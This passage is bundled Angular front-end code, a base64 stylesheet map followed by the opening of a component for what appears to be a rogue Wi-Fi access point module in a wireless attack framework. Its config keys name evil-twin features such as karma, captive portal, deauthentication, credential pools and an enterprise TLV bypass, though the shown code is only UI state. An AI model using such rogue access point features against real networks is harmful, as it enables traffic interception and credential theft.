YmVsIHtcbiAgICAgICAgICAgIGNvbG9yOiAjZmZmO1xuICAgICAgICAgICAgbWFyZ2luLXJpZ2h0OiA1cHg7XG4gICAgICAgIH1cbiAgICAgICAgLnByZWZsaWdodC1kZXRhaWwge1xuICAgICAgICAgICAgY29sb3I6ICR0ZXh0TXV0ZWQ7XG4gICAgICAgIH1cbiAgICB9XG5cbiAgICAucHJlZmxpZ2h0LW9rIGkge1xuICAgICAgICBjb2xvcjogIzI4YTc0NTtcbiAgICB9XG4gICAgLnByZWZsaWdodC13YXJuIGkge1xuICAgICAgICBjb2xvcjogI2ZmYzEwNztcbiAgICB9XG4gICAgLnByZWZsaWdodC1lcnJvciBpIHtcbiAgICAgICAgY29sb3I6ICNkYzM1NDU7XG4gICAgfVxufVxuXG4ucm9ndWUtdmFsaWRhdGlvbiB7XG4gICAgZm9udC1zaXplOiAuNzhyZW07XG4gICAgcGFkZGluZzogLjVyZW0gLjc1cmVtO1xuICAgIHVsIHtcbiAgICAgICAgbWFyZ2luLXRvcDogNHB4O1xuICAgIH1cbn1cblxuLnJvZ3VlLXByZXZpZXcge1xuICAgIGJhY2tncm91bmQtY29sb3I6ICMyMTI1Mjk7XG4gICAgYm9yZGVyOiAxcHggc29saWQgJHBhbmVsQm9yZGVyO1xuICAgIHBhZGRpbmc6IDhweCAxMHB4O1xuICAgIG1hcmdpbi1ib3R0b206IDEwcHg7XG4gICAgcHJlIHtcbiAgICAgICAgbWFyZ2luOiAwO1xuICAgICAgICBjb2xvcjogIzk1RDg1NTtcbiAgICAgICAgZm9udC1zaXplOiAuNzVyZW07XG4gICAgICAgIHdoaXRlLXNwYWNlOiBwcmUtd3JhcDtcbiAgICAgICAgd29yZC1icmVhazogYnJlYWstYWxsO1xuICAgICAgICBtYXgtaGVpZ2h0OiAyMjBweDtcbiAgICAgICAgb3ZlcmZsb3cteTogYXV0bztcbiAgICB9XG59XG5cbi5yb2d1ZS1hY3Rpb25zIHtcbiAgICBkaXNwbGF5OiBmbGV4O1xuICAgIGFsaWduLWl0ZW1zOiBjZW50ZXI7XG4gICAgZmxleC13cmFwOiB3cmFwO1xuICAgIGdhcDogOHB4O1xuICAgIG1hcmdpbi1ib3R0b206IDEwcHg7XG59XG5cbi5yb2d1ZS1sYXN0LWZpbmRpbmdzIHtcbiAgICBtYXJnaW4tdG9wOiAxMHB4O1xufVxuXG4ucm9ndWUtc3RhdHVzLWNhcmQge1xuICAgIGRpc3BsYXk6IGZsZXg7XG4gICAganVzdGlmeS1jb250ZW50OiBzcGFjZS1iZXR3ZWVuO1xuICAgIGFsaWduLWl0ZW1zOiBjZW50ZXI7XG4gICAgZmxleC13cmFwOiB3cmFwO1xuICAgIGJhY2tncm91bmQtY29sb3I6ICMxZjI0Mjg7XG4gICAgYm9yZGVyOiAxcHggc29saWQgIzI4YTc0NTtcbiAgICBib3JkZXItcmFkaXVzOiAzcHg7XG4gICAgcGFkZGluZzogMTBweCAxMnB4O1xuICAgIG1hcmdpbi1ib3R0b206IDZweDtcblxuICAgIC5yb2d1ZS1zdGF0dXMtbWFpbiB7XG4gICAgICAgIGRpc3BsYXk6IGZsZXg7XG4gICAgICAgIGFsaWduLWl0ZW1zOiBjZW50ZXI7XG4gICAgICAgIGZsZXgtd3JhcDogd3JhcDtcbiAgICAgICAgZ2FwOiA4cHg7XG4gICAgfVxuXG4gICAgLnJvZ3VlLXNzaWQge1xuICAgICAgICBmb250LXNpemU6IDFyZW07XG4gICAgICAgIGNvbG9yOiAjZmZmO1xuICAgIH1cblxuICAgIC5yb2d1ZS1zdGF0dXMtYWN0aW9ucyB7XG4gICAgICAgIGRpc3BsYXk6IGZsZXg7XG4gICAgICAgIGdhcDogNnB4O1xuICAgIH1cbn1cblxuLnJvZ3VlLXN0YXR1cy1tZXRhIHtcbiAgICBkaXNwbGF5OiBmbGV4O1xuICAgIGZsZXgtd3JhcDogd3JhcDtcbiAgICBnYXA6IDRweCAxNHB4O1xuICAgIGZvbnQtc2l6ZTogLjc1cmVtO1xuICAgIGNvbG9yOiAkdGV4dE11dGVkO1xuICAgIGJhY2tncm91bmQtY29sb3I6ICRwYW5lbEJnO1xuICAgIGJvcmRlcjogMXB4IHNvbGlkICRwYW5lbEJvcmRlcjtcbiAgICBib3JkZXItcmFkaXVzOiAzcHg7XG4gICAgcGFkZGluZzogNnB4IDEycHg7XG4gICAgbWFyZ2luLWJvdHRvbTogMTBweDtcblxuICAgIHN0cm9uZyB7XG4gICAgICAgIGNvbG9yOiAjY2ZkM2Q4O1xuICAgICAgICBmb250LXdlaWdodDogNjAwO1xuICAgIH1cbn1cblxuLnJvZ3VlLXRhYnMge1xuICAgIGJvcmRlci1ib3R0b206IDFweCBzb2xpZCAkcGFuZWxCb3JkZXI7XG4gICAgbWFyZ2luLWJvdHRvbTogMTBweDtcblxuICAgIC5uYXYtbGluayB7XG4gICAgICAgIGNvbG9yOiAjYWFhO1xuICAgICAgICBmb250LXNpemU6IC44cmVtO1xuICAgICAgICBib3JkZXI6IDA7XG4gICAgICAgIGJhY2tncm91bmQ6IHRyYW5zcGFyZW50O1xuICAgICAgICBwYWRkaW5nOiA2cHggMTBweDtcbiAgICAgICAgY3Vyc29yOiBwb2ludGVyO1xuXG4gICAgICAgICY6aG92ZXIge1xuICAgICAgICAgICAgY29sb3I6ICNmZmY7XG4gICAgICAgIH1cblxuICAgICAgICAmLmFjdGl2ZSB7XG4gICAgICAgICAgICBjb2xvcjogI2ZmZjtcbiAgICAgICAgICAgIGJhY2tncm91bmQtY29sb3I6ICRwYW5lbEJnO1xuICAgICAgICAgICAgYm9yZGVyOiAxcHggc29saWQgJHBhbmVsQm9yZGVyO1xuICAgICAgICAgICAgYm9yZGVyLWJvdHRvbS1jb2xvcjogdHJhbnNwYXJlbnQ7XG4gICAgICAgIH1cblxuICAgICAgICAuYmFkZ2Uge1xuICAgICAgICAgICAgbWFyZ2luLWxlZnQ6IDRweDtcbiAgICAgICAgfVxuICAgIH1cbn1cblxuLnJvZ3VlLXRhYi1jb250ZW50IHtcbiAgICBtaW4taGVpZ2h0OiAyMjBweDtcbn1cblxuLnJvZ3VlLXRhYmxlIHtcbiAgICBmb250LXNpemU6IC43OHJlbTtcbiAgICBtYXJnaW4tYm90dG9tOiA4cHg7XG4gICAgdGgge1xuICAgICAgICBjb2xvcjogI2JiYjtcbiAgICAgICAgZm9udC13ZWlnaHQ6IDYwMDtcbiAgICAgICAgZm9udC1zaXplOiAuNzJyZW07XG4gICAgICAgIHRleHQtdHJhbnNmb3JtOiB1cHBlcmNhc2U7XG4gICAgICAgIGJvcmRlci10b3A6IDA7XG4gICAgICAgIHZlcnRpY2FsLWFsaWduOiBtaWRkbGU7XG4gICAgfVxuICAgIHRkIHtcbiAgICAgICAgdmVydGljYWwtYWxpZ246IG1pZGRsZTtcbiAgICB9XG59XG5cbi5yb2d1ZS1jb3B5IHtcbiAgICBjb2xvcjogIzk1RDg1NSAhaW1wb3J0YW50O1xuICAgIGZvbnQtd2VpZ2h0OiA2MDA7XG4gICAgdGV4dC1kZWNvcmF0aW9uOiBub25lICFpbXBvcnRhbnQ7XG4gICAgcGFkZGluZzogMDtcbiAgICBmb250LXNpemU6IC43OHJlbTtcbn1cblxuLnJvZ3VlLXNlY3JldC1idG4ge1xuICAgIGNvbG9yOiAjOTVEODU1ICFpbXBvcnRhbnQ7XG4gICAgcGFkZGluZzogMCAzcHg7XG4gICAgZm9udC1zaXplOiAuNzVyZW07XG4gICAgdmVydGljYWwtYWxpZ246IG1pZGRsZTtcbiAgICB0ZXh0LWRlY29yYXRpb246IG5vbmUgIWltcG9ydGFudDtcbn1cblxuLnJvZ3VlLWZpbmRpbmctY2FyZCB7XG4gICAgYmFja2dyb3VuZC1jb2xvcjogJHBhbmVsQmc7XG4gICAgYm9yZGVyOiAxcHggc29saWQgJHBhbmVsQm9yZGVyO1xuICAgIGJvcmRlci1yYWRpdXM6IDNweDtcbiAgICBwYWRkaW5nOiA4cHggMTBweDtcbiAgICBtYXJnaW4tYm90dG9tOiAxMHB4O1xuXG4gICAgaDUge1xuICAgICAgICBmb250LXNpemU6IC44NXJlbTtcbiAgICAgICAgY29sb3I6ICNmZmY7XG4gICAgICAgIG1hcmdpbi1ib3R0b206IDZweDtcbiAgICAgICAgaSB7XG4gICAgICAgICAgICBjb2xvcjogIzk1RDg1NTtcbiAgICAgICAgICAgIG1hcmdpbi1yaWdodDogNHB4O1xuICAgICAgICB9XG4gICAgfVxufVxuXG4ucm9ndWUtZW1wdHktZmluZGluZ3Mge1xuICAgIGNvbG9yOiAkdGV4dE11dGVkO1xuICAgIHRleHQtYWxpZ246IGNlbnRlcjtcbiAgICBwYWRkaW5nOiAyNXB4IDEwcHg7XG4gICAgYmFja2dyb3VuZC1jb2xvcjogJHBhbmVsQmc7XG4gICAgYm9yZGVyOiAxcHggZGFzaGVkICRwYW5lbEJvcmRlcjtcbiAgICBib3JkZXItcmFkaXVzOiAzcHg7XG4gICAgaSB7XG4gICAgICAgIG1hcmdpbi1yaWdodDogNXB4O1xuICAgIH1cbn1cblxuLnJvZ3VlLXJ1bm5pbmctY29uZmlnLW5vdGUge1xuICAgIGJhY2tncm91bmQtY29sb3I6ICMyYjMwMzU7XG4gICAgYm9yZGVyLWxlZnQ6IDNweCBzb2xpZCAjMTdhMmI4O1xuICAgIHBhZGRpbmc6IDZweCAxMHB4O1xuICAgIGZvbnQtc2l6ZTogLjc4cmVtO1xuICAgIGNvbG9yOiAjY2ZkM2Q4O1xuICAgIG1hcmdpbi1ib3R0b206IDEwcHg7XG4gICAgaSB7XG4gICAgICAgIGNvbG9yOiAjMTdhMmI4O1xuICAgICAgICBtYXJnaW4tcmlnaHQ6IDRweDtcbiAgICB9XG59XG4iLCI6aG9zdCB7XG4gIGRpc3BsYXk6IGJsb2NrO1xuICBjb2xvcjogI2RkZDtcbn1cblxuLnJvZ3VlLWFwIHtcbiAgcGFkZGluZzogNXB4IDAgMjBweCAwO1xufVxuXG4ucm9ndWUtaGVhZGVyIHtcbiAgbWFyZ2luLWJvdHRvbTogMTJweDtcbn1cbi5yb2d1ZS1oZWFkZXIgaDQge1xuICBmb250LXNpemU6IDEuMXJlbTtcbiAgbWFyZ2luOiAwO1xufVxuXG4ucm9ndWUtYWxlcnQge1xuICBmb250LXNpemU6IDAuODVyZW07XG4gIHBhZGRpbmc6IDAuNXJlbSAwLjc1cmVtO1xuICBtYXJnaW4tYm90dG9tOiAxMHB4O1xufVxuLnJvZ3VlLWFsZXJ0IC5jbG9zZSB7XG4gIGNvbG9yOiAjZmZmO1xuICBmb250LXNpemU6IDEuMXJlbTtcbiAgcGFkZGluZzogMCAwLjI1cmVtO1xuICBvcGFjaXR5OiAwLjc7XG59XG5cbi5yb2d1ZS1wcmVzZXRzIHtcbiAgZGlzcGxheTogZ3JpZDtcbiAgZ3JpZC10ZW1wbGF0ZS1jb2x1bW5zOiByZXBlYXQoYXV0by1maWxsLCBtaW5tYXgoMTkwcHgsIDFmcikpO1xuICBnYXA6IDhweDtcbiAgbWFyZ2luLWJvdHRvbTogMTRweDtcbn1cblxuLnByZXNldC1jYXJkIHtcbiAgdGV4dC1hbGlnbjogbGVmdDtcbiAgYmFja2dyb3VuZC1jb2xvcjogIzMxMzUzOTtcbiAgYm9yZGVyOiAxcHggc29saWQgIzIxMjUyOTtcbiAgY29sb3I6ICNkZGQ7XG4gIHBhZGRpbmc6IDhweCAxMHB4O1xuICBib3JkZXItcmFkaXVzOiAzcHg7XG4gIGN1cnNvcjogcG9pbnRlcjtcbiAgbGluZS1oZWlnaHQ6IDEuMjU7XG4gIHRyYW5zaXRpb246IGJhY2tncm91bmQtY29sb3IgMC4xNXMsIGJvcmRlci1jb2xvciAwLjE1cztcbn1cbi5wcmVzZXQtY2FyZCBzdHJvbmcge1xuICBkaXNwbGF5OiBibG9jaztcbiAgZm9udC1zaXplOiAwLjgycmVtO1xuICBjb2xvcjogI2ZmZjtcbiAgbWFyZ2luLWJvdHRvbTogM3B4O1xufVxuLnByZXNldC1jYXJkIHNtYWxsIHtcbiAgZGlzcGxheTogYmxvY2s7XG4gIGZvbnQtc2l6ZTogMC43MnJlbTtcbiAgY29sb3I6ICM5YWEwYTY7XG59XG4ucHJlc2V0LWNhcmQ6aG92ZXI6bm90KDpkaXNhYmxlZCkge1xuICBiYWNrZ3JvdW5kLWNvbG9yOiAjM2M0MjQ3O1xuICBib3JkZXItY29sb3I6ICM2Yzc1N2Q7XG59XG4ucHJlc2V0LWNhcmQ6ZGlzYWJsZWQge1xuICBvcGFjaXR5OiAwLjQ1O1xuICBjdXJzb3I6IGRlZmF1bHQ7XG59XG5cbi5yb2d1ZS1zZWN0aW9uIHtcbiAgYmFja2dyb3VuZC1jb2xvcjogIzMxMzUzOTtcbiAgYm9yZGVyOiAxcHggc29saWQgIzIxMjUyOTtcbiAgYm9yZGVyLXJhZGl1czogM3B4O1xuICBwYWRkaW5nOiAxMHB4IDEycHg7XG4gIG1hcmdpbi1ib3R0b206IDEwcHg7XG59XG4ucm9ndWUtc2VjdGlvbiBoNSB7XG4gIGZvbnQtc2l6ZTogMC45cmVtO1xuICBjb2xvcjogI2ZmZjtcbiAgbWFyZ2luLWJvdHRvbTogOHB4O1xufVxuLnJvZ3VlLXNlY3Rpb24gaDUgaSB7XG4gIGNvbG9yOiAjOTVEODU1O1xuICBtYXJnaW4tcmlnaHQ6IDRweDtcbn1cbi5yb2d1ZS1zZWN0aW9uIGxhYmVsIHtcbiAgZm9udC1zaXplOiAwLjc4cmVtO1xuICBjb2xvcjogI2NmZDNkODtcbiAgbWFyZ2luLWJvdHRvbTogM3B4O1xufVxuLnJvZ3VlLXNlY3Rpb24gLmZvcm0tdGV4dCB7XG4gIGZvbnQtc2l6ZTogMC43cmVtO1xuICBjb2xvcjogIzlhYTBhNjtcbn1cbi5yb2d1ZS1zZWN0aW9uIC5wYXJhbS1pbnB1dCB7XG4gIGJhY2tncm91bmQtY29sb3I6ICMzMzM7XG4gIGJvcmRlcjogMXB4IHNvbGlkICMzNTM1MzU7XG4gIGNvbG9yOiAjY2NjO1xuICBmb250LXNpemU6IDAuOHJlbTtcbn1cblxuLnJvZ3VlLWNoZWNrcyAuZm9ybS1jaGVjayB7XG4gIG1hcmdpbi1yaWdodDogMTJweDtcbiAgbWFyZ2luLWJvdHRvbTogMnB4O1xufVxuLnJvZ3VlLWNoZWNrcyAuZm9ybS1jaGVjay1sYWJlbCB7XG4gIGZvbnQtc2l6ZTogMC43OHJlbTtcbiAgY29sb3I6ICNjZmQzZDg7XG4gIGN1cnNvcjogcG9pbnRlcjtcbn1cblxuLnJvZ3VlLXByZWZsaWdodCB7XG4gIGJhY2tncm91bmQtY29sb3I6ICMzMTM1Mzk7XG4gIGJvcmRlcjogMXB4IHNvbGlkICMyMTI1Mjk7XG4gIGJvcmRlci1yYWRpdXM6IDNweDtcbiAgcGFkZGluZzogMTBweCAxMnB4O1xuICBtYXJnaW4tYm90dG9tOiAxMHB4O1xufVxuLnJvZ3VlLXByZWZsaWdodCBoNSB7XG4gIGZvbnQtc2l6ZTogMC45cmVtO1xuICBjb2xvcjogI2ZmZjtcbiAgbWFyZ2luLWJvdHRvbTogOHB4O1xufVxuLnJvZ3VlLXByZWZsaWdodCBoNSBpIHtcbiAgY29sb3I6ICMxN2EyYjg7XG4gIG1hcmdpbi1yaWdodDogNHB4O1xufVxuLnJvZ3VlLXByZWZsaWdodCAuZm9ybS1jaGVjay1sYWJlbCB7XG4gIGZvbnQtc2l6ZTogMC43OHJlbTtcbiAgY29sb3I6ICNjZmQzZDg7XG4gIGN1cnNvcjogcG9pbnRlcjtcbn1cbi5yb2d1ZS1wcmVmbGlnaHQgLnByZWZsaWdodC1yb3cge1xuICBmb250LXNpemU6IDAuNzhyZW07XG4gIHBhZGRpbmc6IDJweCAwO1xuICBkaXNwbGF5OiBmbGV4O1xuICBhbGlnbi1pdGVtczogYmFzZWxpbmU7XG4gIGZsZXgtd3JhcDogd3JhcDtcbn1cbi5yb2d1ZS1wcmVmbGlnaHQgLnByZWZsaWdodC1yb3cgaSB7XG4gIHdpZHRoOiAxNnB4O1xuICBtYXJnaW4tcmlnaHQ6IDNweDtcbn1cbi5yb2d1ZS1wcmVmbGlnaHQgLnByZWZsaWdodC1yb3cgLnByZWZsaWdodC1sYWJlbCB7XG4gIGNvbG9yOiAjZmZmO1xuICBtYXJnaW4tcmlnaHQ6IDVweDtcbn1cbi5yb2d1ZS1wcmVmbGlnaHQgLnByZWZsaWdodC1yb3cgLnByZWZsaWdodC1kZXRhaWwge1xuICBjb2xvcjogIzlhYTBhNjtcbn1cbi5yb2d1ZS1wcmVmbGlnaHQgLnByZWZsaWdodC1vayBpIHtcbiAgY29sb3I6ICMyOGE3NDU7XG59XG4ucm9ndWUtcHJlZmxpZ2h0IC5wcmVmbGlnaHQtd2FybiBpIHtcbiAgY29sb3I6ICNmZmMxMDc7XG59XG4ucm9ndWUtcHJlZmxpZ2h0IC5wcmVmbGlnaHQtZXJyb3IgaSB7XG4gIGNvbG9yOiAjZGMzNTQ1O1xufVxuXG4ucm9ndWUtdmFsaWRhdGlvbiB7XG4gIGZvbnQtc2l6ZTogMC43OHJlbTtcbiAgcGFkZGluZzogMC41cmVtIDAuNzVyZW07XG59XG4ucm9ndWUtdmFsaWRhdGlvbiB1bCB7XG4gIG1hcmdpbi10b3A6IDRweDtcbn1cblxuLnJvZ3VlLXByZXZpZXcge1xuICBiYWNrZ3JvdW5kLWNvbG9yOiAjMjEyNTI5O1xuICBib3JkZXI6IDFweCBzb2xpZCAjMjEyNTI5O1xuICBwYWRkaW5nOiA4cHggMTBweDtcbiAgbWFyZ2luLWJvdHRvbTogMTBweDtcbn1cbi5yb2d1ZS1wcmV2aWV3IHByZSB7XG4gIG1hcmdpbjogMDtcbiAgY29sb3I6ICM5NUQ4NTU7XG4gIGZvbnQtc2l6ZTogMC43NXJlbTtcbiAgd2hpdGUtc3BhY2U6IHByZS13cmFwO1xuICB3b3JkLWJyZWFrOiBicmVhay1hbGw7XG4gIG1heC1oZWlnaHQ6IDIyMHB4O1xuICBvdmVyZmxvdy15OiBhdXRvO1xufVxuXG4ucm9ndWUtYWN0aW9ucyB7XG4gIGRpc3BsYXk6IGZsZXg7XG4gIGFsaWduLWl0ZW1zOiBjZW50ZXI7XG4gIGZsZXgtd3JhcDogd3JhcDtcbiAgZ2FwOiA4cHg7XG4gIG1hcmdpbi1ib3R0b206IDEwcHg7XG59XG5cbi5yb2d1ZS1sYXN0LWZpbmRpbmdzIHtcbiAgbWFyZ2luLXRvcDogMTBweDtcbn1cblxuLnJvZ3VlLXN0YXR1cy1jYXJkIHtcbiAgZGlzcGxheTogZmxleDtcbiAganVzdGlmeS1jb250ZW50OiBzcGFjZS1iZXR3ZWVuO1xuICBhbGlnbi1pdGVtczogY2VudGVyO1xuICBmbGV4LXdyYXA6IHdyYXA7XG4gIGJhY2tncm91bmQtY29sb3I6ICMxZjI0Mjg7XG4gIGJvcmRlcjogMXB4IHNvbGlkICMyOGE3NDU7XG4gIGJvcmRlci1yYWRpdXM6IDNweDtcbiAgcGFkZGluZzogMTBweCAxMnB4O1xuICBtYXJnaW4tYm90dG9tOiA2cHg7XG59XG4ucm9ndWUtc3RhdHVzLWNhcmQgLnJvZ3VlLXN0YXR1cy1tYWluIHtcbiAgZGlzcGxheTogZmxleDtcbiAgYWxpZ24taXRlbXM6IGNlbnRlcjtcbiAgZmxleC13cmFwOiB3cmFwO1xuICBnYXA6IDhweDtcbn1cbi5yb2d1ZS1zdGF0dXMtY2FyZCAucm9ndWUtc3NpZCB7XG4gIGZvbnQtc2l6ZTogMXJlbTtcbiAgY29sb3I6ICNmZmY7XG59XG4ucm9ndWUtc3RhdHVzLWNhcmQgLnJvZ3VlLXN0YXR1cy1hY3Rpb25zIHtcbiAgZGlzcGxheTogZmxleDtcbiAgZ2FwOiA2cHg7XG59XG5cbi5yb2d1ZS1zdGF0dXMtbWV0YSB7XG4gIGRpc3BsYXk6IGZsZXg7XG4gIGZsZXgtd3JhcDogd3JhcDtcbiAgZ2FwOiA0cHggMTRweDtcbiAgZm9udC1zaXplOiAwLjc1cmVtO1xuICBjb2xvcjogIzlhYTBhNjtcbiAgYmFja2dyb3VuZC1jb2xvcjogIzMxMzUzOTtcbiAgYm9yZGVyOiAxcHggc29saWQgIzIxMjUyOTtcbiAgYm9yZGVyLXJhZGl1czogM3B4O1xuICBwYWRkaW5nOiA2cHggMTJweDtcbiAgbWFyZ2luLWJvdHRvbTogMTBweDtcbn1cbi5yb2d1ZS1zdGF0dXMtbWV0YSBzdHJvbmcge1xuICBjb2xvcjogI2NmZDNkODtcbiAgZm9udC13ZWlnaHQ6IDYwMDtcbn1cblxuLnJvZ3VlLXRhYnMge1xuICBib3JkZXItYm90dG9tOiAxcHggc29saWQgIzIxMjUyOTtcbiAgbWFyZ2luLWJvdHRvbTogMTBweDtcbn1cbi5yb2d1ZS10YWJzIC5uYXYtbGluayB7XG4gIGNvbG9yOiAjYWFhO1xuICBmb250LXNpemU6IDAuOHJlbTtcbiAgYm9yZGVyOiAwO1xuICBiYWNrZ3JvdW5kOiB0cmFuc3BhcmVudDtcbiAgcGFkZGluZzogNnB4IDEwcHg7XG4gIGN1cnNvcjogcG9pbnRlcjtcbn1cbi5yb2d1ZS10YWJzIC5uYXYtbGluazpob3ZlciB7XG4gIGNvbG9yOiAjZmZmO1xufVxuLnJvZ3VlLXRhYnMgLm5hdi1saW5rLmFjdGl2ZSB7XG4gIGNvbG9yOiAjZmZmO1xuICBiYWNrZ3JvdW5kLWNvbG9yOiAjMzEzNTM5O1xuICBib3JkZXI6IDFweCBzb2xpZCAjMjEyNTI5O1xuICBib3JkZXItYm90dG9tLWNvbG9yOiB0cmFuc3BhcmVudDtcbn1cbi5yb2d1ZS10YWJzIC5uYXYtbGluayAuYmFkZ2Uge1xuICBtYXJnaW4tbGVmdDogNHB4O1xufVxuXG4ucm9ndWUtdGFiLWNvbnRlbnQge1xuICBtaW4taGVpZ2h0OiAyMjBweDtcbn1cblxuLnJvZ3VlLXRhYmxlIHtcbiAgZm9udC1zaXplOiAwLjc4cmVtO1xuICBtYXJnaW4tYm90dG9tOiA4cHg7XG59XG4ucm9ndWUtdGFibGUgdGgge1xuICBjb2xvcjogI2JiYjtcbiAgZm9udC13ZWlnaHQ6IDYwMDtcbiAgZm9udC1zaXplOiAwLjcycmVtO1xuICB0ZXh0LXRyYW5zZm9ybTogdXBwZXJjYXNlO1xuICBib3JkZXItdG9wOiAwO1xuICB2ZXJ0aWNhbC1hbGlnbjogbWlkZGxlO1xufVxuLnJvZ3VlLXRhYmxlIHRkIHtcbiAgdmVydGljYWwtYWxpZ246IG1pZGRsZTtcbn1cblxuLnJvZ3VlLWNvcHkge1xuICBjb2xvcjogIzk1RDg1NSAhaW1wb3J0YW50O1xuICBmb250LXdlaWdodDogNjAwO1xuICB0ZXh0LWRlY29yYXRpb246IG5vbmUgIWltcG9ydGFudDtcbiAgcGFkZGluZzogMDtcbiAgZm9udC1zaXplOiAwLjc4cmVtO1xufVxuXG4ucm9ndWUtc2VjcmV0LWJ0biB7XG4gIGNvbG9yOiAjOTVEODU1ICFpbXBvcnRhbnQ7XG4gIHBhZGRpbmc6IDAgM3B4O1xuICBmb250LXNpemU6IDAuNzVyZW07XG4gIHZlcnRpY2FsLWFsaWduOiBtaWRkbGU7XG4gIHRleHQtZGVjb3JhdGlvbjogbm9uZSAhaW1wb3J0YW50O1xufVxuXG4ucm9ndWUtZmluZGluZy1jYXJkIHtcbiAgYmFja2dyb3VuZC1jb2xvcjogIzMxMzUzOTtcbiAgYm9yZGVyOiAxcHggc29saWQgIzIxMjUyOTtcbiAgYm9yZGVyLXJhZGl1czogM3B4O1xuICBwYWRkaW5nOiA4cHggMTBweDtcbiAgbWFyZ2luLWJvdHRvbTogMTBweDtcbn1cbi5yb2d1ZS1maW5kaW5nLWNhcmQgaDUge1xuICBmb250LXNpemU6IDAuODVyZW07XG4gIGNvbG9yOiAjZmZmO1xuICBtYXJnaW4tYm90dG9tOiA2cHg7XG59XG4ucm9ndWUtZmluZGluZy1jYXJkIGg1IGkge1xuICBjb2xvcjogIzk1RDg1NTtcbiAgbWFyZ2luLXJpZ2h0OiA0cHg7XG59XG5cbi5yb2d1ZS1lbXB0eS1maW5kaW5ncyB7XG4gIGNvbG9yOiAjOWFhMGE2O1xuICB0ZXh0LWFsaWduOiBjZW50ZXI7XG4gIHBhZGRpbmc6IDI1cHggMTBweDtcbiAgYmFja2dyb3VuZC1jb2xvcjogIzMxMzUzOTtcbiAgYm9yZGVyOiAxcHggZGFzaGVkICMyMTI1Mjk7XG4gIGJvcmRlci1yYWRpdXM6IDNweDtcbn1cbi5yb2d1ZS1lbXB0eS1maW5kaW5ncyBpIHtcbiAgbWFyZ2luLXJpZ2h0OiA1cHg7XG59XG5cbi5yb2d1ZS1ydW5uaW5nLWNvbmZpZy1ub3RlIHtcbiAgYmFja2dyb3VuZC1jb2xvcjogIzJiMzAzNTtcbiAgYm9yZGVyLWxlZnQ6IDNweCBzb2xpZCAjMTdhMmI4O1xuICBwYWRkaW5nOiA2cHggMTBweDtcbiAgZm9udC1zaXplOiAwLjc4cmVtO1xuICBjb2xvcjogI2NmZDNkODtcbiAgbWFyZ2luLWJvdHRvbTogMTBweDtcbn1cbi5yb2d1ZS1ydW5uaW5nLWNvbmZpZy1ub3RlIGkge1xuICBjb2xvcjogIzE3YTJiODtcbiAgbWFyZ2luLXJpZ2h0OiA0cHg7XG59Il19 */"

/***/ }),

/***/ "./src/app/components/rogue-ap/rogue-ap.component.ts":
/*!***********************************************************!*\
  !*** ./src/app/components/rogue-ap/rogue-ap.component.ts ***!
  \***********************************************************/
/*! exports provided: RogueApComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "RogueApComponent", function() { return RogueApComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _services_api_service__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! ../../services/api.service */ "./src/app/services/api.service.ts");
/* harmony import */ var _services_clipboard_service__WEBPACK_IMPORTED_MODULE_3__ = __webpack_require__(/*! ../../services/clipboard.service */ "./src/app/services/clipboard.service.ts");




var RogueApComponent = /** @class */ (function () {
    function RogueApComponent(api, clipboard) {
        this.api = api;
        this.clipboard = clipboard;
        this.cfgKeys = [
            'wifi.interface',
            'wifi.handshakes.file',
            'wifi.rogue.ssid',
            'wifi.rogue.encryption',
            'wifi.rogue.bssid',
            'wifi.rogue.channel',
            'wifi.rogue.password',
            'wifi.rogue.wpa3.wordlist',
            'wifi.rogue.wpa3.tdi',
            'wifi.rogue.owe_transition',
            'wifi.rogue.enterprise.cert',
            'wifi.rogue.enterprise.key',
            'wifi.rogue.enterprise.cn',
            'wifi.rogue.enterprise.tlv_bypass',
            'wifi.rogue.passpoint',
            'wifi.rogue.passpoint.ois',
            'wifi.rogue.passpoint.realms',
            'wifi.rogue.passpoint.domains',
            'wifi.rogue.passpoint.mccmnc',
            'wifi.rogue.karma',
            'wifi.rogue.loud',
            'wifi.rogue.hidden',
            'wifi.rogue.modern_phy',
            'wifi.rogue.essid_strip',
            'wifi.rogue.pool',
            'wifi.rogue.pool.creds',
            'wifi.rogue.filter.ssid',
            'wifi.rogue.filter.ssid.mode',
            'wifi.rogue.filter.mac',
            'wifi.rogue.filter.mac.mode',
            'wifi.rogue.dhcp',
            'wifi.rogue.subnet',
            'wifi.rogue.forward',
            'wifi.rogue.upstream',
            'wifi.rogue.route_overlap',
            'wifi.rogue.dhcp.routes',
            'wifi.rogue.forward_mcast',
            'wifi.rogue.captive_portal',
            'wifi.rogue.soft_deauth',
            'wifi.rogue.autosteer',
            'wifi.rogue.deauth.reason',
            'wifi.rogue.ack_shadow',
            'wifi.rogue.shadow_ssid'
        ];
        this.snapshot = this.emptySnapshot();
        this.cfg = this.defaultCfg();
        this.presets = [];
        this.session = null;
        this.ifaceNames = [];
        this.aliases = {};
        this.rogueEvents = [];
        this.subscriptions = [];
        this.formLoaded = false;
        this.touched = false;
        this.starting = false;
        this.stopping = false;
        this.stopCompeting = true;
        this.liveTab = 'clients';
        this.showPreview = false;
        this.showLastFindings = false;
        this.operatorWarning = false;
        this.revealed = {};
        this.error = '';
        this.status = '';
        this.validationErrors = [];
        this.checks = [];
        this.commandPreview = '';
    }
    RogueApComponent.prototype.ngOnInit = function () {
        var _this = this;
        this.presets = this.buildPresets();
        this.subscriptions = [
            this.api.onNewData.subscribe(function (session) {
                _this.update(session);
            }),
            this.api.onNewEvents.subscribe(function (events) {
                _this.updateEvents(events);
            })
        ];
        this.update(this.api.session);
        this.updateEvents(this.api.events);
    };
    RogueApComponent.prototype.ngOnDestroy = function () {
        for (var i = 0; i < this.subscriptions.length; i++) {
            this.subscriptions[i].unsubscribe();
        }
        this.subscriptions = [];
    };
    RogueApComponent.prototype.emptySnapshot = function () {
        return {
            supported: false,
            running: false,
            recon_running: false,
            bruteforce_running: false,
            interface: '',
            ssid: '',
            bssid: '',
            channel: 0,
            encryption: '',
            karma: false,
            loud: false,
            hidden: false,
            dhcp: false,
            forward: false,
            nat: false,
            upstream: '',
            subnet: '',
            captive_portal: '',
            started_at: '',
            clients: [],
